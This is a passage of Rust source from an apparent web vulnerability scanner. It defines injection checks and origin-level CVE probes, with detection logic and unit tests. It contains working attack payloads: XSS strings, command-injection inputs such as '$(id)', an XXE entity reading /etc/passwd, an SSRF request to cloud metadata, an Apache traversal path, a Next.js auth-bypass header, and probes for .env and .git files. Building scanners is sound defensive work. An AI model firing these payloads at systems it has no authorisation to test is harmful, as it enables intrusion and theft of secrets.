                "\"><svg/onload=alert(1)>",
            ],
            // Inside a <script> block / JS string literal: close the string or the element.
            high: &[
                "';alert(1);//",
                "\";alert(1);//",
                "</script><script>alert(1)</script>",
            ],
            // URL context: a javascript: scheme in an href/src sink.
            insane: &["javascript:alert(1)", "javascript:alert(document.domain)"],
        },
        detection: Detection::Signal(|response, payload| match reflection(&response.body, payload) {
            Reflection::Verbatim => Signal::Reflected,
            Reflection::Encoded => Signal::Inert,
            Reflection::None => Signal::Nothing,
        }),
        explain: "An injected element came back in the response without escaping.",
    }
}

/// Server-side template injection, seen when the expression is evaluated.
pub fn template_injection() -> Check {
    Check {
        id: "ssti",
        name: "Server-side template injection",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &["{{7*'7'}}", "{{7*7}}", "${7*7}", "<%= 7*7 %>"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, payload| {
            if template_evaluated(&response.body, payload) {
                Signal::Evaluated
            } else {
                match reflection(&response.body, payload) {
                    Reflection::Verbatim => Signal::Reflected,
                    Reflection::Encoded => Signal::Inert,
                    Reflection::None => Signal::Nothing,
                }
            }
        }),
        explain: "A template expression was evaluated server-side rather than printed.",
    }
}

/// Command injection, seen when a command's output comes back.
pub fn command_injection() -> Check {
    Check {
        id: "cmdi",
        name: "OS command injection",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[";id", "|id", "`id`", "$(id)", "\nid", "||id"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, payload| {
            if command_output(&response.body) {
                Signal::Evaluated
            } else {
                match reflection(&response.body, payload) {
                    Reflection::Verbatim => Signal::Reflected,
                    Reflection::Encoded => Signal::Inert,
                    Reflection::None => Signal::Nothing,
                }
            }
        }),
        explain: "A shell command's output appeared in the response.",
    }
}

/// Header and CRLF injection.
pub fn crlf_injection() -> Check {
    Check {
        id: "crlf",
        name: "CRLF header injection",
        severity: Severity::Medium,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &["%0d%0aX-Injected: yes", "\r\nX-Injected: yes", "%0d%0a%0d%0a<html>x"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            if response.header("x-injected").is_some() {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "An injected header reached the response, so the value reaches the request head.",
    }
}

/// Log injection: a newline in the value that lands in a log-shaped body.
pub fn log_injection() -> Check {
    Check {
        id: "log.injection",
        name: "Log injection",
        severity: Severity::Low,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &["a%0d%0aERROR: forged", "a\nERROR: forged"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            if response.body.contains("ERROR: forged") {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "A newline in the value produced a second record in the output.",
    }
}

/// Open redirect through a `next`, `url`, or `return` style parameter.
pub fn open_redirect() -> Check {
    Check {
        id: "open.redirect",
        name: "Open redirect",
        severity: Severity::Medium,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "https://example.invalid/",
            "//example.invalid/",
            "/\\example.invalid",
            "https:example.invalid",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| match response.header("location") {
            Some(location) if location.contains("example.invalid") => Signal::Evaluated,
            _ => Signal::Nothing,
        }),
        explain: "The response redirects to a host the site does not control.",
    }
}

/// Server-side request forgery (SSRF) against cloud metadata / local services.
pub fn ssrf() -> Check {
    Check {
        id: "ssrf",
        name: "Server-side request forgery (SSRF)",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:22/",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            let b = &response.body;
            if b.contains("ami-id") || b.contains("instance-id") || b.contains("SSH-2.0-") {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "The server fetched an internal or metadata URL supplied in the parameter.",
    }
}

/// XML external entity (XXE) injection.
pub fn xxe_injection() -> Check {
    Check {
        id: "xxe",
        name: "XML external entity (XXE) injection",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &[
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>",
        ],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            if file_disclosure(&response.body) {
                Signal::Evaluated
            } else {
                Signal::Nothing
            }
        }),
        explain: "An external XML entity resolved a local system file into the response.",
    }
}

/// NoSQL operator injection.
pub fn nosql_injection() -> Check {
    Check {
        id: "nosqli.mongodb",
        name: "NoSQL injection",
        severity: Severity::High,
        min_tier: Tier::Lightweight,
        payloads: Payloads {
            low: &["{\"$gt\":\"\"}", "[$ne]=1"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Signal(|response, _| {
            let lower = response.body.to_ascii_lowercase();
            if lower.contains("mongoerror")
                || lower.contains("mongoservererror")
                || lower.contains("casterror")
            {
                Signal::Error
            } else {
                Signal::Nothing
            }
        }),
        explain: "The response returned a NoSQL driver/query error triggered by an operator payload.",
    }
}

/// NoSQL injection – MongoDB, confirmed by a boolean `$ne`/`$eq` operator pair: the always-matching
/// `$ne` condition leaves the page unchanged while the non-matching `$eq` condition changes it.
///
/// Only the JSON operator-object form is used. A `[$ne]=…` string placed in a parameter *value*
/// (`q=[$ne]=…`) is inert — it builds no operator, because the framework substitutes the whole
/// value rather than injecting a parameter *name* like `q[$ne]=`. Those param-value pairs are
/// deliberately omitted so the rule does not claim coverage it does not have; the `{"$ne":null}`
/// form is the one that turns into a real operator when the value reaches a JSON query body.
pub fn nosql_injection_boolean() -> Check {
    Check {
        id: "nosqli.mongodb.boolean",
        name: "NoSQL injection (boolean)",
        severity: Severity::High,
        min_tier: Tier::Fast,
        payloads: Payloads {
            low: &["{\"$ne\":null}", "{\"$eq\":null}"],
            medium: &["{\"$ne\":\"\"}", "{\"$eq\":\"gulpsuite_nomatch\"}"],
            high: &[],
            insane: &[],
        },
        detection: Detection::BooleanPair {
            pairs: &[
                ("{\"$ne\":null}", "{\"$eq\":null}"),
                ("{\"$ne\":\"\"}", "{\"$eq\":\"gulpsuite_nomatch\"}"),
            ],
        },
        explain: "A MongoDB `$ne` operator object matched every row while `$eq` matched none, proving the value reaches the query as an operator.",
    }
}

/// NoSQL injection – MongoDB, confirmed by a reproducible `$where` time delay (server-side
/// JavaScript `sleep`).
pub fn nosql_injection_time() -> Check {
    Check {
        id: "nosqli.mongodb.time",
        name: "NoSQL injection (time-based)",
        severity: Severity::High,
        min_tier: Tier::Balanced,
        payloads: Payloads {
            low: &["{\"$where\":\"sleep(5000)\"}"],
            medium: &["';sleep(5000);'"],
            high: &["0;return sleep(5000)"],
            insane: &[],
        },
        detection: Detection::TimeDelay { build: nosqli_time_payloads },
        explain: "A MongoDB `$where` JavaScript sleep delayed the response by the requested time, reproducibly, and only when a non-zero delay was asked for.",
    }
}

/// Persistent (stored) cross-site scripting: a unique marker is injected at every insertion point
/// during the audit and hunted for when every crawled page is re-fetched afterwards. Deep only.
pub fn stored_xss() -> Check {
    Check {
        id: "xss.persistent",
        name: "Cross-site scripting (persistent)",
        severity: Severity::High,
        min_tier: Tier::Deep,
        // A representative payload so the strength grouping and the "every rule has payloads"
        // invariant hold; the real per-injection payload is built from a unique marker token.
        payloads: Payloads {
            low: &["\"><svg/onload=alert('gsxMARKER')>"],
            medium: &[],
            high: &[],
            insane: &[],
        },
        detection: Detection::Marker { build: persistent_marker_payload },
        explain: "A marker injected at one address surfaced unescaped when a crawled page was re-fetched, so the payload is stored and served to other visitors.",
    }
}

/// Every check the active scanner runs, in report order.
pub fn all_checks() -> Vec<Check> {
    vec![
        sql_injection(),
        sql_injection_boolean(),
        sql_injection_time(),
        cross_site_scripting(),
        stored_xss(),
        template_injection(),
        command_injection(),
        command_injection_time(),
        path_traversal(),
        local_file_inclusion(),
        ssrf(),
        xxe_injection(),
        nosql_injection(),
        nosql_injection_boolean(),
        nosql_injection_time(),
        crlf_injection(),
        log_injection(),
        open_redirect(),
    ]
}

/// The display names of every active vulnerability check, in the order `all_checks` returns them.
pub fn all_check_names() -> Vec<&'static str> {
    all_checks().iter().map(|check| check.name).collect()
}

/// The active checks whose name is in `enabled`. An empty set selects none, so the caller can let
/// an operator scan for only the vulnerability classes they picked (GitHub issue #3).
pub fn checks_named(enabled: &std::collections::BTreeSet<String>) -> Vec<Check> {
    all_checks()
        .into_iter()
        .filter(|check| enabled.contains(check.name))
        .collect()
}

/// Runs one check against one response and turns a signal into a finding.
pub fn evaluate(check: &Check, url: &str, parameter: &str, payload: &str, response: &Response) -> Option<Finding> {
    // A finding must come from one of this check's own payloads; otherwise any echoed value
    // would be reported as a vulnerability.
    if !check.payloads.all().contains(&payload) {
        return None;
    }
    let Detection::Signal(detect) = check.detection else {
        return None;
    };
    let signal = detect(response, payload);
    if !signal.is_interesting() {
        return None;
    }
    // A bare reflection of a harmless payload is reported one severity step down, because echoing
    // alone does not prove the browser will execute it.
    let severity = match signal {
        // Echoing proves the payload reached the response, which caps how far a finding can go:
        // a high-severity class proven only by reflection is a medium, never a high.
        Signal::Reflected => check.severity.min(Severity::Medium),
        // Encoded-only reflection will not run, so it is informational at most.
        Signal::Inert => Severity::Info,
        _ => check.severity,
    };
    let confidence = match signal {
        Signal::Reflected => "Payload echoed back unchanged.",
        Signal::Error => "Database error text in the response.",
        Signal::Evaluated => "Response changed in a way only the payload can explain.",
        Signal::Delayed => "Response took noticeably longer than the baseline.",
        Signal::Inert => "Payload echoed back percent-encoded, so it would not execute as sent.",
        Signal::Nothing => return None,
    };
    // The SQL error-based rule names its finding by the engine behind the error, when the error
    // fingerprints one; otherwise the finding keeps the plain rule name.
    let name: std::borrow::Cow<'_, str> = if check.id == "sqli.error" && signal == Signal::Error {
        match sql_error_database(&response.body) {
            Some(db) => std::borrow::Cow::Owned(format!("SQL injection \u{2013} {db}")),
            None => std::borrow::Cow::Borrowed(check.name),
        }
    } else {
        std::borrow::Cow::Borrowed(check.name)
    };
    Some(Finding::new(
        &name,
        severity,
        url,
        Some(parameter.to_string()),
        payload,
        &format!("{confidence} {}", check.explain),
    ))
}

/// Differential active evaluation against the un-injected `baseline` response:
/// eliminates false positives where an error signature, template number, or reflected token
/// was already present in `baseline`, or where a server-side check (`SQL injection`,
/// `OS command injection`, `Server-side template injection`) only echoed the input without
/// server-side error or execution evidence.
pub fn evaluate_against_baseline(
    check: &Check,
    url: &str,
    parameter: &str,
    payload: &str,
    baseline: &Response,
    response: &Response,
) -> Option<Finding> {
    if !check.payloads.all().contains(&payload) {
        return None;
    }
    let Detection::Signal(detect) = check.detection else {
        return None;
    };
    let signal = detect(response, payload);
    if !signal.is_exploitable() {
        return None;
    }
    // If the baseline already triggered the exact same detector signal, it is a pre-existing
    // page artifact rather than a vulnerability caused by `payload`.
    let base_signal = detect(baseline, payload);
    if base_signal == signal {
        return None;
    }
    // Server-side execution/error checks require actual Error or Evaluated signals during live scans,
    // not mere parameter echoing.
    if matches!(
        check.name,
        "SQL injection" | "OS command injection" | "Server-side template injection"
    ) && matches!(signal, Signal::Reflected | Signal::Inert)
    {
        return None;
    }
    // For SSTI (`{{7*7}}` -> `49`), verify the evaluated number was not already in `baseline.body`.
    if check.name == "Server-side template injection" && baseline.body.contains("49") {
        return None;
    }
    // For reflected XSS, only report when the response is HTML (or has no explicit non-HTML Content-Type).
    if check.name == "Cross-site scripting (reflected)" {
        let ct = response
            .header("content-type")
            .unwrap_or("text/html")
            .to_ascii_lowercase();
        if !ct.contains("html") && !ct.contains("xml") {
            return None;
        }
    }
    evaluate(check, url, parameter, payload, response)
}

/// Evaluates a declarative Custom Scan Check (`.bcheck` script or ProjectDiscovery Nuclei `.yaml` template)
/// against `response`.
pub fn evaluate_bcheck(
    name: &str,
    script: &str,
    url: &str,
    response: &Response,
) -> Option<Finding> {
    if super::nuclei::is_nuclei_template(script) {
        if let Ok(tmpl) = super::nuclei::parse_nuclei_template(script) {
            return super::nuclei::evaluate_template_on_response(&tmpl, url, response);
        }
    }
    // Extract quoted condition string from `if "<needle>" in {latest.response.body}` or `matches "<regex>"`
    for line in script.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("if ") && trimmed.contains("in {latest.response.body}") {
            let mut quotes = trimmed.split('"');
            let _ = quotes.next();
            if let Some(needle) = quotes.next() {
                if !needle.is_empty() && response.body.contains(needle) {
                    let sev = if script.contains("severity: high") {
                        Severity::High
                    } else if script.contains("severity: medium") {
                        Severity::Medium
                    } else if script.contains("severity: low") {
                        Severity::Low
                    } else {
                        Severity::Info
                    };
                    return Some(Finding::new(
                        name,
                        sev,
                        url,
                        None,
                        needle,
                        "Matched custom BCheck response condition.",
                    ));
                }
            }
        }
    }
    None
}

static OSV_CACHE: std::sync::LazyLock<
    std::sync::Mutex<std::collections::HashMap<(String, String), Option<(Severity, String, String)>>>,
> = std::sync::LazyLock::new(|| std::sync::Mutex::new(std::collections::HashMap::new()));

/// Queries Google's Worldwide OSV/CVE/NVD/GHSA Database (`https://api.osv.dev/v1/query`) in real time
/// for any discovered `(ecosystem, package, version)` tuple during Deep Audit & Crawl.
/// Results are cached in `OSV_CACHE` (bounded to 512 entries) so each package version is queried at most once.
pub async fn query_live_osv_cves(
    url: &str,
    ecosystem: &str,
    package: &str,
    version: &str,
) -> Option<Finding> {
    let key = (format!("{ecosystem}:{package}"), version.to_string());
    if let Ok(guard) = OSV_CACHE.lock() {
        if let Some(cached) = guard.get(&key) {
            return cached.as_ref().map(|(sev, evidence, explain)| {
                Finding::new(
                    "Vulnerable JavaScript dependency",
                    *sev,
                    url,
                    Some(format!("{package} {version}")),
                    evidence,
                    explain,
                )
            });
        }
    }

    let payload = serde_json::json!({
        "version": version,
        "package": {
            "name": package,
            "ecosystem": ecosystem
        }
    })
    .to_string();

    let req = format!(
        "POST /v1/query HTTP/1.1\r\n\
         Host: api.osv.dev\r\n\
         User-Agent: Gulpsuite/{}\r\n\
         Content-Type: application/json\r\n\
         Content-Length: {}\r\n\
         Connection: close\r\n\r\n\
         {payload}",
        env!("CARGO_PKG_VERSION"),
        payload.len()
    );

    let outcome = tokio::time::timeout(std::time::Duration::from_secs(4), async {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let tcp = tokio::net::TcpStream::connect(("api.osv.dev", 443)).await.ok()?;
        let connector = tokio_rustls::TlsConnector::from(crate::tls::client_config_arc(&[]).ok()?);
        let domain = rustls::pki_types::ServerName::try_from("api.osv.dev").ok()?;
        let mut tls = connector.connect(domain, tcp).await.ok()?;
        tls.write_all(req.as_bytes()).await.ok()?;
        let mut buf = Vec::with_capacity(16_384);
        let mut chunk = [0u8; 4096];
        while buf.len() < 131_072 {
            let n = tls.read(&mut chunk).await.ok()?;
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&chunk[..n]);
        }
        String::from_utf8(buf).ok()
    })
    .await
    .ok()
    .flatten();

    let parsed_entry = outcome.and_then(|raw_resp| {
        let (_, body) = crate::analysis::split_message(&raw_resp);
        let json_start = body.find('{')?;
        let json_end = body.rfind('}')?;
        let val: serde_json::Value = serde_json::from_str(&body[json_start..=json_end]).ok()?;
        let vulns = val.get("vulns")?.as_array()?;
        if vulns.is_empty() {
            return None;
        }
        let mut ids = Vec::new();
        let mut cwes = Vec::new();
        let mut top_sev = Severity::Medium;
        let mut first_summary = String::new();

        for v in vulns.iter().take(6) {
            if let Some(id) = v.get("id").and_then(|s| s.as_str()) {
                ids.push(id.to_string());
            }
            if let Some(aliases) = v.get("aliases").and_then(|a| a.as_array()) {
                for al in aliases {
                    if let Some(s) = al.as_str() {
                        if (s.starts_with("CVE-") || s.starts_with("GHSA-"))
                            && !ids.iter().any(|existing| existing == s)
                        {
                            ids.push(s.to_string());
                        }
                    }
                }
            }
            if first_summary.is_empty() {
                if let Some(sum) = v.get("summary").and_then(|s| s.as_str()) {
                    first_summary = sum.trim().to_string();
                }
            }
            if let Some(db_spec) = v.get("database_specific") {
                if let Some(sev_str) = db_spec.get("severity").and_then(|s| s.as_str()) {
                    match sev_str.to_ascii_uppercase().as_str() {
                        "CRITICAL" | "HIGH" => top_sev = Severity::High,
                        "LOW" if top_sev != Severity::High => top_sev = Severity::Low,
                        _ => {}
                    }
                }
                if let Some(cwe_arr) = db_spec.get("cwe_ids").and_then(|a| a.as_array()) {
                    for c in cwe_arr {
                        if let Some(cs) = c.as_str() {
                            if !cwes.iter().any(|e| e == cs) {
                                cwes.push(cs.to_string());
                            }
                        }
                    }
                }
            }
        }
        if ids.is_empty() {
            return None;
        }
        if first_summary.is_empty() {
            first_summary = format!("Known vulnerabilities in {package} {version}");
        }
        let cwe_str = if cwes.is_empty() {
            "CWE-1395".to_string()
        } else {
            cwes.join(", ")
        };
        let ids_str = ids.join(", ");
        let evidence = format!("{package} {version} (OSV/NVD Advisory): {ids_str}");
        let explain = format!("{first_summary} ({cwe_str}) — https://osv.dev/ — https://nvd.nist.gov/");
        Some((top_sev, evidence, explain))
    });

    if let Ok(mut guard) = OSV_CACHE.lock() {
        if guard.len() >= 512 {
            guard.clear();
        }
        guard.insert(key, parsed_entry.clone());
    }

    parsed_entry.map(|(sev, evidence, explain)| {
        Finding::new(
            "Vulnerable JavaScript dependency",
            sev,
            url,
            Some(format!("{package} {version}")),
            &evidence,
            &explain,
        )
    })
}

/// Active High-Impact CVE & Exposure Probes executed per target origin during Deep Audit & Crawl:
/// 1. `CVE-2025-29927` — Next.js `x-middleware-subrequest` Authorization Bypass on 401/403 endpoints
/// 2. `CVE-2021-41773` / `CVE-2021-42013` — Apache HTTP Server 2.4.49/2.4.50 Path Traversal
/// 3. `CVE-2021-28164` / `CVE-2021-34429` — Jetty / Tomcat `/%2e/WEB-INF/web.xml` URI Normalization Bypass
/// 4. `CVE-2022-22965` / `CWE-200` — Spring Boot `/actuator/env` & `/.env` & `/.git/HEAD` exposure
pub async fn audit_origin_cve_probes(
    seed_url: &str,
    pages: &[(String, u16)],
    session: &crate::scanner::session::ScanSession,
    gate: &crate::scanner::pause::PauseGate,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let Some((scheme, rest)) = seed_url.split_once("://") else {
        return findings;
    };
    let authority = rest.split('/').next().unwrap_or(rest);
    if authority.is_empty() {
        return findings;
    };
    let origin = format!("{scheme}://{authority}");
    let Some((host, port, tls, base_req)) = InjectionPoint::baseline_request(&format!("{origin}/"))
    else {
        return findings;
    };
    if !gate.wait().await {
        return findings;
    }
    let baseline_resp = session
        .send(&host, port, &base_req, tls, 6_000)
        .await
        .ok()
        .map(|(_, t)| crate::scanner::http::parse_response(&t));

    // 1. Next.js Middleware Authorization Bypass (`CVE-2025-29927`) on any 401/403 page. A page
    // that reads as a logout or a destructive action is never probed.
    let protected = pages.iter().filter(|(url, s)| {
        (*s == 401 || *s == 403) && !crate::scanner::js_crawl::page::never_follow(url)
    });
    for (page_url, status) in protected.take(3) {
        let path = crate::scanner::http::path_of(page_url);
        let bypass_req = format!(
            "GET {path} HTTP/1.1\r\n\
             Host: {authority}\r\n\
             x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware\r\n\
             Connection: close\r\n\r\n"
        );
        if !gate.wait().await {
            return findings;
        }
        if let Ok((code, text)) = session.send(&host, port, &bypass_req, tls, 6_000).await {
            let resp = crate::scanner::http::parse_response(&text);
            if code == 200 && resp.body.len() > 64 {
                findings.push(Finding::new(
                    "Access control bypass (CVE-2025-29927)",
                    Severity::High,
                    page_url,
                    Some("x-middleware-subrequest".into()),
                    &format!("HTTP {status} -> HTTP 200 OK with x-middleware-subrequest header"),
                    "Next.js middleware authorization check bypassed via x-middleware-subrequest recursion header (CVE-2025-29927, CWE-285) — https://nvd.nist.gov/vuln/detail/CVE-2025-29927",
                ));
            }
        }
    }

    // 2. Origin-level high-impact CVE & exposure path probes (verified against baseline to prevent false positives)
    let origin_probes: &[(&str, &str, Severity, &str, &str)] = &[
        (
            "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            "root:x:0:0:",
            Severity::High,
            "File path traversal (CVE-2021-41773)",
            "Apache HTTP Server 2.4.49/2.4.50 path traversal and RCE via /cgi-bin/.%2e/ (CVE-2021-41773, CVE-2021-42013, CWE-22) — https://nvd.nist.gov/vuln/detail/CVE-2021-41773",
        ),
        (
            "/%2e/WEB-INF/web.xml",
            "<web-app",
            Severity::High,
            "Source code disclosure (CVE-2021-28164)",
            "Eclipse Jetty / servlet container URI normalization bypass disclosing /WEB-INF/web.xml (CVE-2021-28164, CVE-2021-34429, CWE-200) — https://nvd.nist.gov/vuln/detail/CVE-2021-28164",
        ),
        (
            "/actuator/env",
            "\"propertySources\"",
            Severity::High,
            "Spring Boot Actuator environment exposure",
            "Spring Boot /actuator/env endpoint is publicly accessible, disclosing environment properties and potential RCE vectors (CVE-2022-22965, CWE-200).",
        ),
        (
            "/.git/HEAD",
            "ref: refs/heads/",
            Severity::Medium,
            "Source code disclosure (.git/HEAD)",
            "Exposed Git repository metadata at /.git/HEAD allows source code reconstruction (CWE-538).",
        ),
        (
            "/.env",
            "DB_PASSWORD=",
            Severity::High,
            "Private key disclosed (.env)",
            "Exposed application .env configuration file containing credentials/secrets (CWE-200).",
        ),
    ];

    for &(path, needle, sev, title, explain) in origin_probes {
        if baseline_resp
            .as_ref()
            .is_some_and(|b| b.body.contains(needle))
        {
            continue;
        }
        let probe_url = format!("{origin}{path}");
        let req = format!(
            "GET {path} HTTP/1.1\r\nHost: {authority}\r\nConnection: close\r\n\r\n"
        );
        if !gate.wait().await {
            return findings;
        }
        if let Ok((code, text)) = session.send(&host, port, &req, tls, 5_000).await {
            if code == 200 {
                let resp = crate::scanner::http::parse_response(&text);
                if resp.body.contains(needle) {
                    findings.push(Finding::new(
                        title,
                        sev,
                        &probe_url,
                        None,
                        needle,
                        explain,
                    ));
                }
            }
        }
    }

    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn checks_named_selects_only_the_requested_vulnerability_classes() {
        use std::collections::BTreeSet;
        let all = all_check_names();
        assert!(all.contains(&"SQL injection") && all.contains(&"Cross-site scripting (reflected)"));
        assert_eq!(checks_named(&all.iter().map(|s| s.to_string()).collect()).len(), all.len());

        let pick: BTreeSet<String> = ["SQL injection", "Open redirect"].iter().map(|s| s.to_string()).collect();
        let names: Vec<_> = checks_named(&pick).into_iter().map(|c| c.name).collect();
        assert_eq!(names, vec!["SQL injection", "Open redirect"]);

        assert!(checks_named(&BTreeSet::new()).is_empty(), "no class selected runs nothing");
        let unknown: BTreeSet<String> = ["Made up"].iter().map(|s| s.to_string()).collect();
        assert!(checks_named(&unknown).is_empty());
    }
    use crate::scanner::http::parse_response;

    fn body(raw: &str) -> Response {
        parse_response(&format!("HTTP/1.1 200 OK\r\n\r\n{raw}"))
    }

    #[test]
    fn every_rule_has_a_stable_id_and_min_tier() {
        let checks = all_checks();
        let mut ids: Vec<&str> = checks.iter().map(|c| c.id).collect();
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), checks.len(), "rule ids must be unique");
        assert!(checks.iter().any(|c| c.id == "sqli.error"));
        for c in &checks {
            assert!(!c.payloads.all().is_empty(), "{} has no payloads", c.id);
        }
        // The confirmed time-based and boolean rules only run on deeper tiers; the rest stay
        // Lightweight.
        assert_eq!(sql_injection().min_tier, Tier::Lightweight);
        assert_eq!(sql_injection_boolean().min_tier, Tier::Fast);
        assert_eq!(sql_injection_time().min_tier, Tier::Balanced);
        assert_eq!(command_injection_time().min_tier, Tier::Balanced);
        assert_eq!(nosql_injection_boolean().min_tier, Tier::Fast);
        assert_eq!(nosql_injection_time().min_tier, Tier::Balanced);
        assert_eq!(stored_xss().min_tier, Tier::Deep);
        for c in &checks {
            if !matches!(
                c.id,
                "sqli.boolean"
                    | "sqli.time"
                    | "cmdi.time"
                    | "nosqli.mongodb.boolean"
                    | "nosqli.mongodb.time"
                    | "xss.persistent"
            ) {
                assert_eq!(c.min_tier, Tier::Lightweight, "{} min_tier", c.id);
            }
        }
    }

    #[test]
    fn payloads_accumulate_by_strength() {
        let p = Payloads { low: &["a"], medium: &["b"], high: &["c"], insane: &["d"] };
        assert_eq!(p.up_to(Strength::Low), ["a"]);
        assert_eq!(p.up_to(Strength::Medium), ["a", "b"]);
        assert_eq!(p.up_to(Strength::High), ["a", "b", "c"]);
        assert_eq!(p.up_to(Strength::Insane), ["a", "b", "c", "d"]);
        assert_eq!(p.all(), p.up_to(Strength::Insane));
    }

    #[test]
    fn every_check_has_payloads_and_a_detector() {
        for check in all_checks() {
            assert!(!check.payloads.all().is_empty(), "{} has no payloads", check.name);
            assert!(!check.explain.is_empty(), "{} has no explanation", check.name);
            let response = body("");
            // A blank response must never look like a finding.
            let found = evaluate(&check, "http://a.test/", "p", check.payloads.all()[0], &response);
            assert!(found.is_none(), "{} fired on an empty response", check.name);
        }
    }

    #[test]
    fn sql_error_text_is_a_finding() {
        let check = sql_injection();
        let response = body("You have an error in your SQL syntax near 'x'");
        let finding = evaluate(&check, "http://a.test/", "id", "'", &response).expect("missed");
        // A generic syntax error with no engine fingerprint stays the plain name.
        assert_eq!(finding.name, "SQL injection");
        assert_eq!(finding.severity, Severity::High);
    }

    #[test]
    fn a_sql_error_is_named_by_its_database() {
        assert_eq!(
            sql_error_database("You have an error in your SQL syntax; MySQL server"),
            Some("MySQL")
        );
        assert_eq!(
            sql_error_database("org.postgresql.util.PSQLException: ..."),
            Some("PostgreSQL")
        );
        assert_eq!(sql_error_database("<html>fine</html>"), None);
    }

    #[test]
    fn a_known_database_error_names_the_finding() {
        let check = sql_injection();
        let mysql = body(
            "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version",
        );
        let finding = evaluate(&check, "http://a.test/", "id", "'", &mysql).expect("missed");
        assert_eq!(finding.name, "SQL injection \u{2013} MySQL");
        assert_eq!(finding.severity, Severity::High);

        let pg = body("org.postgresql.util.PSQLException: ERROR: unterminated quoted string");
        let finding = evaluate(&check, "http://a.test/", "id", "'", &pg).expect("missed");
        assert_eq!(finding.name, "SQL injection \u{2013} PostgreSQL");
    }

    fn marker_for(token: &str) -> StoredMarker {
        let payload = persistent_marker_payload(token);
        StoredMarker {
            token: token.to_string(),
            url: "http://a.test/post?comment=1".into(),
            parameter: "comment".into(),
            active: active_marker_form(&payload).to_string(),
            payload,
        }
    }

    #[test]
    fn stored_markers_match_only_the_active_payload_form() {
        let token = new_marker_token();
        let other = new_marker_token();
        assert_ne!(token, other, "each marker token must be unique");
        let markers = vec![marker_for(&token), marker_for(&other)];

        // Raw, unescaped storage: the executable markup is present -> a finding (only the first).
        let raw = format!("<div class=\"comment\">{}</div>", persistent_marker_payload(&token));
        let hits = markers_found_in(&raw, &markers);
        assert_eq!(hits.len(), 1, "only the surfaced marker should be reported");
        assert_eq!(hits[0].token, token);
        assert_eq!(hits[0].parameter, "comment");

        assert!(markers_found_in("<p>nothing here</p>", &markers).is_empty());
    }

    #[test]
    fn escaped_or_encoded_storage_is_not_a_persistent_finding() {
        let token = new_marker_token();
        let markers = vec![marker_for(&token)];
        let active = active_marker_form(&persistent_marker_payload(&token)).to_string();

        // HTML-escaped storage: the bare token still appears, but the executable markup does not, so
        // matching on the active form (not the token) must NOT report it.
        let escaped = active.replace('<', "&lt;").replace('>', "&gt;");
        assert!(escaped.contains(&token), "the token itself survives HTML-escaping");
        assert!(
            markers_found_in(&format!("<div>{escaped}</div>"), &markers).is_empty(),
            "HTML-escaped (safe) storage must not be reported as stored XSS"
        );

        // Percent-encoded storage is likewise inert.
        let encoded = crate::scanner::http::encode(&active);
        assert!(
            markers_found_in(&format!("<div>{encoded}</div>"), &markers).is_empty(),
            "percent-encoded (safe) storage must not be reported as stored XSS"
        );

        // The raw, executable form IS reported.
        assert_eq!(
            markers_found_in(&format!("<div>{active}</div>"), &markers).len(),
            1,
            "the raw executable markup must be reported"
        );
    }

    #[test]
    fn oracle_error_codes_do_not_match_incidental_words() {
        assert_eq!(sql_error_database("ORA-00933: SQL command not properly ended"), Some("Oracle"));
        assert_eq!(sql_error_database("ORA-01756 quoted string"), Some("Oracle"));
        // A word that merely ends in "ora-" must not be read as an Oracle error.
        assert_eq!(sql_error_database("the flora- and fauna- of the region"), None);
        // MySQL's "server" phrase must not be captured by MSSQL's signatures.
        assert_eq!(
            sql_error_database("Warning: supplied argument is not a valid MySQL server handle"),
            Some("MySQL")
        );
        assert_eq!(
            sql_error_database("[Microsoft][ODBC SQL Server Driver] Unclosed quotation mark"),
            Some("MSSQL")
        );
    }

    #[test]
    fn reflected_sql_only_drops_one_step() {
        let check = sql_injection();
        let response = body("you searched for ' OR '1'='1 and found nothing");
        let finding = evaluate(&check, "http://a.test/", "id", "' OR '1'='1", &response).expect("missed");
        assert_eq!(finding.severity, Severity::Medium, "reflection alone is not proof of injection");
    }

    #[test]
    fn traversal_is_detected_from_etc_passwd() {
        let check = path_traversal();
        let response = body("root:x:0:0:root:/root:/bin/bash");
        let finding =
            evaluate(&check, "http://a.test/", "file", "../../../../../../etc/passwd", &response)
                .expect("missed");
        assert_eq!(finding.severity, Severity::High);
        assert_eq!(finding.parameter.as_deref(), Some("file"));
    }

    #[test]
    fn traversal_ignores_an_ordinary_error() {
        let check = path_traversal();
        let response = body("404 not found");
        assert!(evaluate(&check, "http://a.test/", "file", "x", &response).is_none());
    }

    #[test]
